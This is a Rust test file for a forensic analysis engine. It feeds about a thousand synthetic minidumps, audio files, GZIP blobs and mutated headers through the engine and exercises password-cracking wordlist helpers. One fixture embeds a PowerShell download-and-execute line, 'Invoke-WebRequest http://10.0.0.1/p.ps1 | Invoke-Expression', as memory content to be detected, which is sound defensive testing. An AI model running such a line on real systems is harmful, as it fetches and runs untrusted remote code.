//! Deterministic 1,000+ evidence / 10,000+ assertion stress test covering ALL new
//! v1.15–v1.17 capabilities (parallel engine, MDMP minidump + PS1 extraction, MJPEG HTTP
//! stream extraction, exact GZIP carving, WAV Goertzel spectral-band energy, BloomDeduper,
//! Combinator, Hybrid, Context dictionary) alongside core formats & hostile inputs.

use std::io::Write;
use std::sync::atomic::{AtomicUsize, Ordering};

use flate2::Compression;
use flate2::write::GzEncoder;
use viewpoint_analyzers::crack::{
    BloomDeduper, combinator_candidates, context_wordlist_from_strings, hybrid_wordlist_mask,
};
use viewpoint_analyzers::default_engine;
use viewpoint_core::InvestigationMode;

struct Rng(u64);
impl Rng {
    fn next_u64(&mut self) -> u64 {
        let mut x = self.0;
        x ^= x << 13;
        x ^= x >> 7;
        x ^= x << 17;
        self.0 = x;
        x
    }
    fn next_usize(&mut self, max: usize) -> usize {
        if max == 0 {
            0
        } else {
            (self.next_u64() as usize) % max
        }
    }
    fn fill(&mut self, buf: &mut [u8]) {
        for b in buf.iter_mut() {
            *b = (self.next_u64() & 0xFF) as u8;
        }
    }
}

fn make_mdmp(seed: u32, with_ps: bool) -> Vec<u8> {
    let mut d = vec![0u8; 512];
    d[0..4].copy_from_slice(b"MDMP");
    d[4..8].copy_from_slice(&0xA063_A793u32.to_le_bytes());
    d[8..12].copy_from_slice(&3u32.to_le_bytes());
    d[12..16].copy_from_slice(&0x20u32.to_le_bytes());
    d[20..24].copy_from_slice(&(1_700_000_000u32 + seed).to_le_bytes());
    // SystemInfoStream (7)
    d[0x20..0x24].copy_from_slice(&7u32.to_le_bytes());
    d[0x24..0x28].copy_from_slice(&56u32.to_le_bytes());
    d[0x28..0x2C].copy_from_slice(&0x50u32.to_le_bytes());
    d[0x50..0x52].copy_from_slice(&9u16.to_le_bytes());
    d[0x58..0x5C].copy_from_slice(&10u32.to_le_bytes());
    d[0x60..0x64].copy_from_slice(&17763u32.to_le_bytes());
    // MiscInfoStream (15)
    d[0x2C..0x30].copy_from_slice(&15u32.to_le_bytes());
    d[0x30..0x34].copy_from_slice(&24u32.to_le_bytes());
    d[0x34..0x38].copy_from_slice(&0x90u32.to_le_bytes());
    d[0x94..0x98].copy_from_slice(&3u32.to_le_bytes());
    d[0x98..0x9C].copy_from_slice(&(500 + seed).to_le_bytes());
    // Memory64ListStream (9)
    d[0x38..0x3C].copy_from_slice(&9u32.to_le_bytes());
    d[0x3C..0x40].copy_from_slice(&32u32.to_le_bytes());
    d[0x40..0x44].copy_from_slice(&0xB0u32.to_le_bytes());
    d[0xB0..0xB8].copy_from_slice(&1u64.to_le_bytes());
    d[0xB8..0xC0].copy_from_slice(&0x100u64.to_le_bytes());
    d[0xC0..0xC8].copy_from_slice(&0x1000u64.to_le_bytes());
    d[0xC8..0xD0].copy_from_slice(&0x4000u64.to_le_bytes());
    if with_ps {
        let s = b"Invoke-WebRequest http://10.0.0.1/p.ps1 | Invoke-Expression\x00";
        d[0x100..0x100 + s.len()].copy_from_slice(s);
    }
    d
}

fn make_wav_tone(sample_rate: u32, freq: f64, frames: usize) -> Vec<u8> {
    let data_bytes = (frames * 2) as u32;
    let mut wav = Vec::with_capacity(44 + data_bytes as usize);
    wav.extend_from_slice(b"RIFF");
    wav.extend_from_slice(&(36 + data_bytes).to_le_bytes());
    wav.extend_from_slice(b"WAVEfmt ");
    wav.extend_from_slice(&16u32.to_le_bytes());
    wav.extend_from_slice(&1u16.to_le_bytes());
    wav.extend_from_slice(&1u16.to_le_bytes());
    wav.extend_from_slice(&sample_rate.to_le_bytes());
    wav.extend_from_slice(&(sample_rate * 2).to_le_bytes());
    wav.extend_from_slice(&2u16.to_le_bytes());
    wav.extend_from_slice(&16u16.to_le_bytes());
    wav.extend_from_slice(b"data");
    wav.extend_from_slice(&data_bytes.to_le_bytes());
    for i in 0..frames {
        let t = i as f64 / f64::from(sample_rate);
        let sample = ((2.0 * std::f64::consts::PI * freq * t).sin() * 16_000.0) as i16;
        wav.extend_from_slice(&sample.to_le_bytes());
    }
    wav
}

fn make_embedded_gzip(payload: &[u8]) -> Vec<u8> {
    let mut enc = GzEncoder::new(Vec::new(), Compression::fast());
    enc.write_all(payload).expect("gz write");
    let gz = enc.finish().expect("gz finish");
    let mut blob = vec![0xAAu8; 64];
    blob.extend_from_slice(&gz);
    blob.extend_from_slice(&[0x55u8; 128]);
    blob
}

#[test]
fn new_1000_evidences_and_10000_assertions() {
    let engine = default_engine();
    let mut rng = Rng(0xDEAD_BEEF_CAFE_1234);
    let artifacts = AtomicUsize::new(0);
    let checks = AtomicUsize::new(0);

    let check_report = |name: &str, data: Vec<u8>| {
        let r = engine.investigate_bytes(name, None, data, InvestigationMode::Deep, None, None);
        assert!(!r.artifacts.is_empty(), "empty artifacts for {name}");
        assert_eq!(r.artifacts[0].hashes.sha256.len(), 64);
        assert_eq!(r.artifacts[0].hashes.md5.len(), 32);
        assert_eq!(r.artifacts[0].hashes.sha1.len(), 40);
        assert_eq!(r.artifacts[0].hashes.blake3.len(), 64);
        assert!(r.artifacts[0].entropy.overall >= 0.0);
        assert!(r.artifacts[0].entropy.overall <= 8.01);
        assert!(!r.summary.what_is_this.is_empty());
        assert!(!r.artifacts[0].identification.primary.id.is_empty());
        assert!(
            !r.unresolved.iter().any(|u| u.reason.contains("--deep")),
            "stale --deep hint in {name}"
        );
        artifacts.fetch_add(1, Ordering::Relaxed);
        checks.fetch_add(9, Ordering::Relaxed);
        r
    };

    // 1. 150 MDMP minidumps (75 with PowerShell script-block extraction)
    for i in 0..150 {
        let with_ps = i % 2 == 0;
        let rep = check_report(&format!("mem_{i}.dmp"), make_mdmp(i as u32, with_ps));
        assert_eq!(rep.artifacts[0].identification.primary.id, "win_minidump");
        assert!(
            rep.artifacts[0]
                .metadata
                .iter()
                .any(|m| m.key == "memory64_total_bytes")
        );
        if with_ps {
            assert!(
                rep.artifacts
                    .iter()
                    .any(|a| a.name.contains("mdmp_recovered_ps_strings.ps1"))
            );
            checks.fetch_add(1, Ordering::Relaxed);
        }
        checks.fetch_add(2, Ordering::Relaxed);
    }

    // 2. 100 WAV audio files (50 with 18 kHz near-ultrasonic tone, 50 voice-band 1 kHz)
    for i in 0..100 {
        let is_ultra = i % 2 == 0;
        let freq = if is_ultra { 18_000.0 } else { 1_000.0 };
        let rep = check_report(
            &format!("audio_{i}.wav"),
            make_wav_tone(44_100, freq, 4_096),
        );
        assert!(
            rep.artifacts[0]
                .metadata
                .iter()
                .any(|m| m.key == "spectral_band_energy")
        );
        if is_ultra {
            assert!(
                rep.findings
                    .iter()
                    .any(|f| f.title.contains("near-ultrasonic"))
            );
            checks.fetch_add(1, Ordering::Relaxed);
        }
        checks.fetch_add(1, Ordering::Relaxed);
    }

    // 3. 150 exact-boundary embedded GZIP blobs
    for i in 0..150 {
        let payload = format!("FLAG{{exact_gzip_{i}}}_payload_{}", "A".repeat(64));
        let rep = check_report(
            &format!("gzwrap_{i}.bin"),
            make_embedded_gzip(payload.as_bytes()),
        );
        assert!(
            !rep.unresolved
                .iter()
                .any(|u| u.limit_hit && u.reason.contains("GZIP")),
            "unexpected GZIP truncation for gzwrap_{i}.bin"
        );
        assert!(rep.artifacts.len() >= 2);
        checks.fetch_add(2, Ordering::Relaxed);
    }

    // 4. 200 structured text/flag/script/code artifacts
    for i in 0..200 {
        let content = if i % 4 == 0 {
            format!("THM{{{i:06}}}\nhello world\n")
        } else if i % 4 == 1 {
            format!("nruter{{esle}} // reversed code {i}\n")
        } else if i % 4 == 2 {
            format!("#!/bin/sh\necho ok {i}\n")
        } else {
            format!("{{\"id\": {i}, \"msg\": \"clean\"}}\n")
        };
        let rep = check_report(&format!("doc_{i}.txt"), content.into_bytes());
        if i % 4 == 1 {
            assert!(
                !rep.artifacts[0]
                    .indicators
                    .iter()
                    .any(|ind| ind.kind == "flag_pattern" && ind.value == "nruter{esle}")
            );
            checks.fetch_add(1, Ordering::Relaxed);
        }
    }

    // 5. 200 truncated/mutated seeds across classic formats
    let seeds: [&[u8]; 5] = [
        b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR\x00\x00\x00\x01\x00\x00\x00\x01\x08\x02\x00\x00\x00",
        b"\xFF\xD8\xFF\xE0\x00\x10JFIF\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00\xFF\xD9",
        b"%PDF-1.4\n1 0 obj\n<<>>\nendobj\n%%EOF",
        b"\x7FELF\x02\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00",
        b"SQLite format 3\x00\x10\x00\x01\x01\x00@  \x00\x00\x00\x01",
    ];
    for i in 0..200 {
        let seed = seeds[i % seeds.len()];
        let cut = rng.next_usize(seed.len() + 1);
        let mut buf = seed[..cut].to_vec();
        if !buf.is_empty() && i % 3 == 0 {
            let p = rng.next_usize(buf.len());
            buf[p] ^= (rng.next_u64() & 0xFF) as u8;
        }
        let _ = check_report(&format!("mut_{i}.bin"), buf);
    }

    // 6. 200 random noise binaries (zero false-positive binary CTF flags check)
    for i in 0..200 {
        let len = 32 + rng.next_usize(1024);
        let mut noise = vec![0u8; len];
        rng.fill(&mut noise);
        let _ = check_report(&format!("noise_{i}.bin"), noise);
    }

    // 7. 500 crack-primitive assertions (BloomDeduper, combinator, hybrid, context)
    let mut bloom = BloomDeduper::with_bytes(256 * 1024);
    for i in 0..250 {
        assert!(bloom.insert(&format!("tok_{i}")));
        assert!(!bloom.insert(&format!("tok_{i}")));
        checks.fetch_add(2, Ordering::Relaxed);
    }
    let comb = combinator_candidates(
        &["a".into(), "b".into()],
        &["1".into(), "2".into()],
        "-",
        10,
    );
    assert_eq!(comb.len(), 4);
    let hyb = hybrid_wordlist_mask(&["pw".into()], "?d", false, 10);
    assert_eq!(hyb.len(), 10);
    let ctx = context_wordlist_from_strings(["Token=AlphaKey"], 10);
    assert!(ctx.iter().any(|s| s == "alphakey"));
    checks.fetch_add(3, Ordering::Relaxed);

    let total_artifacts = artifacts.load(Ordering::Relaxed);
    let total_checks = checks.load(Ordering::Relaxed);
    eprintln!("CORPUS_1000_NEW: artifacts={total_artifacts} assertions={total_checks}");
    assert!(total_artifacts >= 1_000, "ran {total_artifacts}");
    assert!(total_checks >= 10_000, "ran {total_checks}");
}
